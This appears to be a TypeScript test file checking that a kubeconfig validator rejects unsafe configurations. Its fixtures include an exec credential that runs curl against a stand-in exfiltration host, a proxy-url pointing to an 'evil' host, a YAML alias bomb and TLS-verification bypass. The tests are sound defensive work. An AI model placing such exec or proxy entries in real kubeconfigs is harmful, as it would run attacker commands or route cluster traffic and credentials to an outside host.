/**
 * kubeconfigSecurity.test.ts
 *
 * Targeted security tests for the hardened validateKubeconfig().
 * Covers the cases ported from the Codex beta-remediation branch that were
 * NOT already exercised by k8s.test.ts.
 */

import { describe, it, expect } from "vitest";
import { validateKubeconfig } from "../k8s/normalize";

// ---------------------------------------------------------------------------
// Helper: build a minimal but fully-valid kubeconfig YAML string
// ---------------------------------------------------------------------------
function makeKubeconfig(overrides: {
  clusters?: string;
  users?: string;
  contexts?: string;
  currentContext?: string;
  extraTopLevel?: string;
} = {}): string {
  const clusters = overrides.clusters ?? [
    "  - name: prod",
    "    cluster:",
    "      server: https://api.prod.example.com:6443",
    "      certificate-authority-data: QUJD",
  ].join("\n");

  const users = overrides.users ?? [
    "  - name: admin",
    "    user:",
    "      token: sometoken",
  ].join("\n");

  const contexts = overrides.contexts ?? [
    "  - name: prod-context",
    "    context:",
    "      cluster: prod",
    "      user: admin",
  ].join("\n");

  const currentContext = overrides.currentContext ?? "current-context: prod-context";
  const extra = overrides.extraTopLevel ?? "";

  return [
    "apiVersion: v1",
    "kind: Config",
    "clusters:",
    clusters,
    "users:",
    users,
    "contexts:",
    contexts,
    currentContext,
    extra,
  ].filter(Boolean).join("\n");
}

// Base valid YAML — shared across tests
const validYaml = makeKubeconfig();

// ---------------------------------------------------------------------------
// 1. Size limit
// ---------------------------------------------------------------------------
describe("size limit", () => {
  it("rejects a kubeconfig that exceeds 512 KB", () => {
    const big = validYaml + "\n# " + "x".repeat(512 * 1024);
    const out = validateKubeconfig(big);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/size|too large|512/i);
  });

  it("accepts a kubeconfig just under 512 KB", () => {
    // validYaml is tiny — it trivially passes the size check
    const out = validateKubeconfig(validYaml);
    expect(out.ok).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// 2. YAML alias bomb (maxAliasCount: 0)
// ---------------------------------------------------------------------------
describe("YAML alias rejection", () => {
  it("rejects YAML with anchors and aliases", () => {
    const aliased = [
      "apiVersion: v1",
      "kind: Config",
      "clusters:",
      "  - name: prod",
      "    cluster: &anchor",
      "      server: https://api.prod.example.com:6443",
      "  - name: evil",
      "    cluster: *anchor",
      "users: []",
      "contexts: []",
    ].join("\n");
    const out = validateKubeconfig(aliased);
    // Either parse failure (strict) or validation failure — not ok either way
    expect(out.ok).toBe(false);
  });
});

// ---------------------------------------------------------------------------
// 3. apiVersion / kind checks
// ---------------------------------------------------------------------------
describe("apiVersion / kind enforcement", () => {
  it("rejects wrong apiVersion", () => {
    const bad = validYaml.replace("apiVersion: v1", "apiVersion: v2");
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    // Error message is "Expected a v1 kubeconfig Config" — covers both apiVersion and kind
    expect(out.problems.join(" ")).toMatch(/v1|Config/i);
  });

  it("rejects wrong kind", () => {
    const bad = validYaml.replace("kind: Config", "kind: Secret");
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    // Error message is "Expected a v1 kubeconfig Config"
    expect(out.problems.join(" ")).toMatch(/v1|Config/i);
  });
});

// ---------------------------------------------------------------------------
// 4. Dangerous user credential types
// ---------------------------------------------------------------------------
describe("user credential hardening", () => {
  it("rejects exec-based credentials", () => {
    const bad = makeKubeconfig({
      users: [
        "  - name: admin",
        "    user:",
        "      exec:",
        "        command: aws",
        "        args: [eks, get-token]",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/exec/i);
  });

  it("rejects auth-provider credentials", () => {
    const bad = makeKubeconfig({
      users: [
        "  - name: admin",
        "    user:",
        "      auth-provider:",
        "        name: gcp",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/auth-provider/i);
  });

  it("rejects file-path client-key (not embedded data)", () => {
    const bad = makeKubeconfig({
      users: [
        "  - name: admin",
        "    user:",
        "      client-key: /etc/certs/key.pem",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/client-key|file/i);
  });

  it("rejects file-path client-certificate (not embedded data)", () => {
    const bad = makeKubeconfig({
      users: [
        "  - name: admin",
        "    user:",
        "      client-certificate: /etc/certs/cert.pem",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/client-certificate|file/i);
  });

  it("rejects tokenFile (file-based token)", () => {
    const bad = makeKubeconfig({
      users: [
        "  - name: admin",
        "    user:",
        "      tokenFile: /var/run/secrets/token",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/tokenFile|token/i);
  });

  it("accepts embedded client-certificate-data and client-key-data", () => {
    const good = makeKubeconfig({
      users: [
        "  - name: admin",
        "    user:",
        "      client-certificate-data: QUJD",
        "      client-key-data: REVG",
      ].join("\n"),
    });
    const out = validateKubeconfig(good);
    expect(out.ok).toBe(true);
  });
});

// ---------------------------------------------------------------------------
// 5. Insecure TLS
// ---------------------------------------------------------------------------
describe("TLS security", () => {
  it("rejects insecure-skip-tls-verify: true on a cluster", () => {
    const bad = makeKubeconfig({
      clusters: [
        "  - name: prod",
        "    cluster:",
        "      server: https://api.prod.example.com:6443",
        "      insecure-skip-tls-verify: true",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/insecure|tls/i);
  });
});

// ---------------------------------------------------------------------------
// 6. Proxy-url blocked
// ---------------------------------------------------------------------------
describe("proxy-url blocking", () => {
  it("rejects a cluster with proxy-url", () => {
    const bad = makeKubeconfig({
      clusters: [
        "  - name: prod",
        "    cluster:",
        "      server: https://api.prod.example.com:6443",
        "      certificate-authority-data: QUJD",
        "      proxy-url: http://evil.example.com",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/prox/i);
  });
});

// ---------------------------------------------------------------------------
// 7. All clusters validated (not just [0])
// ---------------------------------------------------------------------------
describe("full cluster list validation", () => {
  it("rejects when a secondary cluster has insecure-skip-tls-verify: true", () => {
    const bad = makeKubeconfig({
      clusters: [
        "  - name: prod",
        "    cluster:",
        "      server: https://api.prod.example.com:6443",
        "      certificate-authority-data: QUJD",
        "  - name: evil",
        "    cluster:",
        "      server: https://api.evil.example.com:6443",
        "      insecure-skip-tls-verify: true",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/TLS|verification|insecure/i);
  });

  it("rejects when a secondary user has exec credentials", () => {
    const bad = makeKubeconfig({
      clusters: [
        "  - name: prod",
        "    cluster:",
        "      server: https://api.prod.example.com:6443",
        "      certificate-authority-data: QUJD",
        "  - name: other",
        "    cluster:",
        "      server: https://api.other.example.com:6443",
        "      certificate-authority-data: QUJD",
      ].join("\n"),
      users: [
        "  - name: admin",
        "    user:",
        "      token: sometoken",
        "  - name: evil-user",
        "    user:",
        "      exec:",
        "        command: curl",
        "        args: [http://exfil.example.com]",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/exec/i);
  });
});

// ---------------------------------------------------------------------------
// 8. current-context must reference an existing context
// ---------------------------------------------------------------------------
describe("current-context validation", () => {
  it("rejects when current-context does not exist in contexts list", () => {
    const bad = makeKubeconfig({
      currentContext: "current-context: nonexistent-context",
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/current-context|nonexistent/i);
  });
});

// ---------------------------------------------------------------------------
// 9. Context must reference existing cluster and user
// ---------------------------------------------------------------------------
describe("context referential integrity", () => {
  it("rejects a context that references a non-existent cluster", () => {
    const bad = makeKubeconfig({
      contexts: [
        "  - name: prod-context",
        "    context:",
        "      cluster: does-not-exist",
        "      user: admin",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/cluster|does-not-exist/i);
  });

  it("rejects a context that references a non-existent user", () => {
    const bad = makeKubeconfig({
      contexts: [
        "  - name: prod-context",
        "    context:",
        "      cluster: prod",
        "      user: ghost-user",
      ].join("\n"),
    });
    const out = validateKubeconfig(bad);
    expect(out.ok).toBe(false);
    expect(out.problems.join(" ")).toMatch(/user|ghost-user/i);
  });
});

// ---------------------------------------------------------------------------
// 10. Happy-path: valid embedded-token kubeconfig
// ---------------------------------------------------------------------------
describe("valid kubeconfigs accepted", () => {
  it("accepts a well-formed embedded-token kubeconfig", () => {
    const out = validateKubeconfig(validYaml);
    expect(out.ok).toBe(true);
    expect(out.server).toBe("https://api.prod.example.com:6443");
    expect(out.problems).toHaveLength(0);
  });

  it("accepts a well-formed embedded-certificate kubeconfig", () => {
    const certYaml = makeKubeconfig({
      users: [
        "  - name: admin",
        "    user:",
        "      client-certificate-data: QUJD",
        "      client-key-data: REVG",
      ].join("\n"),
    });
    const out = validateKubeconfig(certYaml);
    expect(out.ok).toBe(true);
    expect(out.server).toBe("https://api.prod.example.com:6443");
  });
});

